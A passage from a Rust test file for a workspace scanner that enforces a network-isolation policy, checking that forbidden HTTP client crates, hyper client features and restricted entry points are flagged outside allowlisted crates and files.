    let (dir, members) = evil("", benign);
    assert!(scan_workspace(dir.path(), &members, None).is_empty());
}

#[test]
fn negative_control_restricts_gateway_and_extension_entry_points() {
    let uses = "use libra_governor_extension::ProviderClient;\npub fn f() { let _ = ProviderClient::new(); libra_governor_gateway::server::run_gateway; post_signed; }\n";
    // Anywhere outside the allowlist: flagged.
    let (dir, members) = evil("", uses);
    let v = scan_workspace(dir.path(), &members, None);
    for e in [
        "ProviderClient",
        "post_signed",
        "libra_governor_gateway::server",
    ] {
        assert!(
            v.iter()
                .any(|x| matches!(x, Violation::EntryPoint { entry, .. } if entry == e)),
            "{e} not flagged: {v:?}"
        );
    }
    // The one allowlisted daemon file may name ProviderClient/gateway server,
    // but another daemon file or `post_signed` may not.
    let (dir, members) = workspace(&[(
        "daemon",
        "",
        &[
            ("src/server.rs", "pub fn f() { let _ = ProviderClient::new(); libra_governor_gateway::server::run_gateway; }\n"),
            ("src/other.rs", "pub fn g() { let _ = ProviderClient::new(); }\n"),
        ],
    )]);
    let v = scan_workspace(dir.path(), &members, None);
    assert!(!v.iter().any(
        |x| matches!(x, Violation::EntryPoint { file, .. } if file.ends_with("src/server.rs"))
    ));
    assert!(v.iter().any(
        |x| matches!(x, Violation::EntryPoint { file, .. } if file.ends_with("src/other.rs"))
    ));
}

#[test]
fn negative_control_flags_a_lockfile_with_a_forbidden_client_crate() {
    let (dir, members) = evil("", "");
    write(
        &dir.path().join("Cargo.lock"),
        "[[package]]\nname = \"reqwest\"\n[[package]]\nname = \"sentry-core\"\n[[package]]\nname = \"aws-config\"\n[[package]]\nname = \"serde\"\n[[package]]\nname = \"mio\"\n",
    );
    let v = scan_workspace(dir.path(), &members, None);
    for n in ["reqwest", "sentry-core", "aws-config"] {
        assert!(v.contains(&Violation::LockedCrate(n.to_string())), "{n}");
    }
    // The reviewed stack's transitive crates are not flagged.
    assert!(!v.contains(&Violation::LockedCrate("serde".to_string())));
    assert!(!v.contains(&Violation::LockedCrate("mio".to_string())));
}

#[test]
fn negative_control_flags_laundering_through_gateway_or_extension() {
    let (dir, members) = workspace(&[
        ("gateway", "", &[]),
        (
            "evil",
            "[dependencies]\nlibra-governor-gateway = { path = \"../gateway\" }\n",
            &[],
        ),
    ]);
    let v = scan_workspace(dir.path(), &members, None);
    assert!(v
        .iter()
        .any(|x| matches!(x, Violation::UnexpectedDependent { krate, .. } if krate == "evil")));
}

#[test]
fn negative_control_flags_a_crate_missing_from_workspace_members() {
    let (dir, members) = evil("", "");
    write(
        &dir.path().join("crates/stowaway/Cargo.toml"),
        "[package]\nname = \"stowaway\"\n",
    );
    let v = unlisted_members(dir.path(), &members);
    assert!(v.contains(&Violation::UnlistedMember("crates/stowaway".to_string())));
}

#[test]
fn allowlisted_crates_are_exempt_only_for_their_listed_dependencies() {
    assert!(dep_allowed("gateway", "hyper-rustls", "normal"));
    assert!(dep_allowed("extension", "hyper", "dev"));
    assert!(dep_allowed("daemon", "hyper", "dev"));
    // The daemon's *normal* dependencies stay network-free.
    assert!(!dep_allowed("daemon", "hyper", "normal"));
    assert!(!dep_allowed("daemon", "reqwest", "dev"));
    assert!(!dep_allowed("cli", "hyper", "dev"));
    assert!(!dep_allowed("evidence-adapter", "tokio", "normal"));
}

#[test]
fn negative_control_flags_a_local_ui_hyper_client_feature() {
    for features in [
        "[\"http1\", \"client\"]",
        "[\"client-legacy\"]",
        "[\"full\"]",
    ] {
        let manifest =
            format!("[dependencies]\nhyper = {{ version = \"1\", features = {features} }}\n");
        let (dir, members) = workspace(&[("local-ui", &manifest, &[])]);
        assert!(!local_ui_client_features(&members).is_empty(), "{features}");
        // `local-ui` is allowlisted for hyper, so only the feature check
        // (not the dependency scan) catches this.
        assert!(scan_workspace(dir.path(), &members, None)
            .iter()
            .all(|v| !matches!(v, Violation::Dependency { dep, .. } if dep == "hyper")));
    }
    let ok = "[dependencies]\nhyper = { version = \"1\", features = [\"http1\", \"server\"] }\nhyper-util = { version = \"0.1\", features = [\"server\", \"http1\", \"tokio\"] }\n";
    let (_dir, members) = workspace(&[("local-ui", ok, &[])]);
    assert!(local_ui_client_features(&members).is_empty());
}

#[test]
fn negative_control_flags_hyper_client_source_in_local_ui() {
    let src = "use hyper::client::conn::http1;\nuse hyper_util::client::legacy::Client;\n";
    let (dir, members) = workspace(&[("local-ui", "", &[("src/extra.rs", src)])]);
    let v = scan_workspace(dir.path(), &members, None);
    for p in ["hyper::client", "hyper_util::client"] {
        assert!(
            v.iter().any(|x| matches!(
                x,
                Violation::Source { file, pattern } if pattern == p && file.contains("local-ui")
            )),
            "{p} not flagged in local-ui: {v:?}"
        );
    }
}

#[test]
fn negative_control_flags_the_local_ui_entry_point_everywhere_but_the_dashboard_cmd() {
    let uses = "pub fn f() { let _ = libra_governor_local_ui::serve::bind; }\n";
    let (dir, members) = workspace(&[
        ("cli", "", &[("src/dashboard_cmd.rs", uses)]),
        ("evil", "", &[("src/extra.rs", uses)]),
    ]);
    let v = scan_workspace(dir.path(), &members, None);
    let is_entry = |x: &Violation, file_suffix: &str| {
        matches!(
            x,
            Violation::EntryPoint { file, entry }
                if file.ends_with(file_suffix) && entry == "libra_governor_local_ui::serve"
        )
    };
    assert!(
        v.iter().any(|x| is_entry(x, "crates/evil/src/extra.rs")),
        "{v:?}"
    );
    assert!(
        !v.iter().any(|x| is_entry(x, "src/dashboard_cmd.rs")),
        "the dashboard subcommand is the one allowlisted file: {v:?}"
    );
    let rows: Vec<_> = ENTRY_POINT_ALLOWLIST
        .iter()
        .filter(|(_, e)| *e == "libra_governor_local_ui::serve")
        .collect();
    assert_eq!(
        rows,
        vec![&(
            "crates/cli/src/dashboard_cmd.rs",
            "libra_governor_local_ui::serve"
        )]
    );
}

#[test]
fn negative_control_flags_the_sync_client_entry_point_everywhere_but_the_sync_tick() {
    let uses =
        "use libra_governor_sync_client as sc;\npub fn f() { let _ = sc::MAX_REQUEST_BYTES; }\n";
    let (dir, members) = workspace(&[
        ("daemon", "", &[("src/sync_tick.rs", uses)]),
        ("evil", "", &[("src/extra.rs", uses)]),
    ]);
    let v = scan_workspace(dir.path(), &members, None);
    let is_entry = |x: &Violation, file_suffix: &str| {
        matches!(
            x,
            Violation::EntryPoint { file, entry }
                if file.ends_with(file_suffix) && entry == "libra_governor_sync_client"
        )
    };
    assert!(
        v.iter().any(|x| is_entry(x, "crates/evil/src/extra.rs")),
        "{v:?}"
    );
    assert!(
        !v.iter().any(|x| is_entry(x, "src/sync_tick.rs")),
        "the sync tick is the one allowlisted file: {v:?}"
    );
    let rows: Vec<_> = ENTRY_POINT_ALLOWLIST
        .iter()
        .filter(|(_, e)| *e == "libra_governor_sync_client")
        .collect();
    assert_eq!(
        rows,
        vec![&(
            "crates/daemon/src/sync_tick.rs",
            "libra_governor_sync_client"
        )]
    );
}

#[test]
fn sync_client_rows_match_the_manifest() {
    // Every allowlist row naming sync-client must match a real dependency
    // (a stale row would silently widen what the crate may add later), every
    // network dependency it has must be listed, its source row must be live,
    // and its allowed dependents must really depend on it.
    let members = load_members(&workspace_root());
    let find = |name: &str| members.iter().find(|m| m.krate == name).expect(name);
    let sync = find("sync-client");
    for (krate, dep, kind) in DEP_ALLOWLIST.iter().filter(|(c, _, _)| *c == "sync-client") {
        assert_ne!(*dep, "*", "sync-client rows are per dependency");
        assert!(
            sync.deps.iter().any(|d| d.name == *dep && d.kind == *kind),
            "stale DEP_ALLOWLIST row: {krate} {dep} {kind}"
        );
    }
    for d in sync.deps.iter().filter(|d| is_network_dep(d)) {
        assert!(
            dep_allowed("sync-client", &d.name, d.kind),
            "unlisted network dependency: {} {}",
            d.name,
            d.kind
        );
    }
    assert!(SOURCE_ALLOWLIST.contains(&"sync-client"));
    assert!(
        sync.dir.join("src").is_dir(),
        "the source row names a live crate"
    );
    for dependent in SYNC_CLIENT_DEPENDENTS {
        assert!(
            find(dependent)
                .deps
                .iter()
                .any(|d| d.name == "libra-governor-sync-client"),
            "stale SYNC_CLIENT_DEPENDENTS entry: {dependent}"
        );
    }
    // And nobody else depends on it.
    for m in &members {
        if !SYNC_CLIENT_DEPENDENTS.contains(&m.krate.as_str()) {
            assert!(
                m.deps
                    .iter()
                    .all(|d| d.name != "libra-governor-sync-client"),
                "{} must not depend on the sync client",
                m.krate
            );
        }
    }
}
